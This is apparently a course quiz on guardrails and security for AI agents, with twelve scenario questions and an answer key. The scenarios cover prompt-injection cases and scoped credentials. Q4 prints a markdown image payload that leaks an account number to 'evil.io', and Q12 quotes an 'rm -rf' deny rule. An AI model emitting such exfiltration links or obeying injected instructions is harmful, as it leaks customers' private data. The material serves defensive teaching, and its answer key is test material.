# Quiz · 07 Guardrails and security (12 questions, ~20 min)

Exam style: scenario, one best answer, plausible distractors. Answer before opening each answer. Aim for 9/12.

## Guard functions (topics 2-3)

**Q1.** A support agent reads tickets, can query the CRM and can email anyone. A ticket's hidden text makes it email another customer's record to an outside address. The system prompt already says to ignore instructions found in tickets. Which control most directly closes this path?  
A. Add delimiters and a stronger warning around ticket text in the prompt.  
B. Run an injection classifier on tickets and drop flagged ones.  
C. Recipient allowlisting or human approval on the email tool, plus CRM access scoped to the ticket's own account.  
D. Log and alert on every outbound email.

<details><summary>Answer</summary>

**C.** Deterministic controls outside the model. A is advisory, B is probabilistic and will miss some attacks, D only detects after the data has left.
</details>

**Q2.** All your agents share one long-lived static API key stored in an environment variable. Which improvement is best?  
A. Give each agent its own identity using workload identity federation and short-lived, least-privilege credentials.  
B. Rotate the shared key every month.  
C. Move the key into a secrets manager and inject it at startup.  
D. Encrypt the environment variable at rest.

<details><summary>Answer</summary>

**A.** Per-agent, short-lived, scoped credentials limit blast radius and enable audit. B, C and D still leave one shared, powerful key.
</details>

**Q3.** After an exfiltration incident, the team proposes complete audit logging of every tool call as the main fix. What will it achieve?  
A. It prevents a repeat by deterring injected instructions.  
B. It supports detection and investigation, but does not block the next attack by itself.  
C. It replaces approvals, because logs can be reviewed daily.  
D. It lets the model self-correct by reading its own logs.

<details><summary>Answer</summary>

**B.** Logging is detection; prevention needs enforcement. C is wrong for irreversible actions: review after the fact is too late.
</details>

## Exfil output filter (topics 2-3)

**Q4.** Your UI renders the agent's markdown. An injected ticket makes the agent end replies with `![](https://evil.io/p.png?d=<account number>)`. What is the fix?  
A. Disable the agent's tool calls.  
B. Tell the model in the system prompt never to emit images.  
C. Block-list `evil.io` in the renderer.  
D. Filter model output and allow-list the hosts that links and images may point to.

<details><summary>Answer</summary>

**D.** The browser fetching the image URL leaks the data, so rendered output is an external-communication channel. A doesn't touch this path, B is advisory, C misses the next domain.
</details>

**Q5.** Attackers register fresh domains daily for these exfiltration URLs. Which filter design holds up best?  
A. An allow-list of approved hosts; everything else is blocked.  
B. A block-list refreshed hourly from a threat feed.  
C. A domain reputation score with a cutoff.  
D. A regex that flags suspicious query parameters.

<details><summary>Answer</summary>

**A.** An allow-list fails closed, so unknown hosts are blocked. B, C and D let a brand-new host through until a feed, score or pattern catches up.
</details>

## Trifecta audit (topic 2)

**Q6.** Which agent is highest risk?  
A. A web researcher: browses the web, posts summaries to a public Slack channel, no private data.  
B. A billing agent: reads customer records, replies only to the authenticated customer in chat.  
C. An HR bot: reads private HR data and uploaded résumés (untrusted), outputs only to an HR dashboard.  
D. Support triage: reads inbound tickets (untrusted), accesses the CRM (private) and can email any address.

<details><summary>Answer</summary>

**D.** It has all three legs of the lethal trifecta: untrusted input, private data and external communication. A, B and C each lack at least one leg.
</details>

**Q7.** The web researcher agent (no private data today) is about to get access to internal documentation "to be more helpful". It posts to a Slack channel that includes external guests. What changes?  
A. Little: it only reads the documents.  
B. Only costs change, since context grows.  
C. It gains the private-data leg while already having untrusted input and external output, so scope the data or gate the sends first.  
D. It becomes safer, because it has better information.

<details><summary>Answer</summary>

**C.** Adding the third leg creates the exploit path. Reading is exactly how private data gets into the context that can then be sent out.
</details>

## Tool policy (topic 3)

**Q8.** An agent was told in its system prompt never to run destructive shell commands, yet an injected README got it to run one. What is the dependable control?  
A. A longer prompt with examples of forbidden commands.  
B. A PreToolUse-style hook or policy layer that inspects each tool call and blocks destructive commands deterministically, ideally inside a sandbox.  
C. A second model that reviews each command before it runs.  
D. Asking the model to confirm before every command.

<details><summary>Answer</summary>

**B.** Policy enforced outside the model, with a sandbox as a second layer. A, C and D still rely on a model that can be manipulated.
</details>

**Q9.** The same policy has an "ask a human" outcome for unrecognized commands. The agent will run unattended at night. What should "ask" become?  
A. Auto-approve after a 60-second timeout.  
B. Allow if a similar command was approved before.  
C. Allow but log it for the morning.  
D. Deny the action, notify, and wait.

<details><summary>Answer</summary>

**D.** With nobody to answer, approval gates must fail safe. A, B and C all turn "unknown" into "allowed".
</details>

## FP/FN tuning (topic 3)

**Q10.** A prompt-injection classifier gates a wire-transfer action. Missing an attack is unacceptable; some false alarms are fine. What do you do?  
A. Choose the threshold that minimizes false alarms.  
B. Choose the threshold that maximizes F1.  
C. Set the most permissive threshold that still flags every known attack, and route flagged items to human approval.  
D. Block every flagged item outright.

<details><summary>Answer</summary>

**C.** Zero false negatives on the irreversible path, with a human gate absorbing the false alarms. A and B trade away recall, D turns false alarms into blocked legitimate payments.
</details>

**Q11.** A content filter blocks 10% of legitimate requests and users start working around it. What now?  
A. Measure false positives and negatives on labeled examples, tune it, and keep deterministic gates only where actions are irreversible.  
B. Disable it.  
C. Make it stricter so users stop trying.  
D. Replace it with a longer system prompt.

<details><summary>Answer</summary>

**A.** Too many false positives gets a guardrail bypassed. B removes protection, C worsens it, D swaps a measured control for an unmeasured one.
</details>

## Permission modes (topic 4)

**Q12.** Your team runs Claude Code in `acceptEdits` mode, and the settings contain a deny rule for `Bash(rm -rf:*)`. A CI job in that mode runs `rm -rf build`. What happens?  
A. Allowed, because `acceptEdits` approves file changes.  
B. Asked, because it's a Bash command.  
C. Allowed, because `build` is an ordinary folder inside the project.  
D. Denied: a deny rule applies in every mode, not just the modes that ask.

<details><summary>Answer</summary>

**D.** Deny rules are checked before the mode, and changing the mode does not lift them. A mode should never be the only control on a destructive command.
</details>
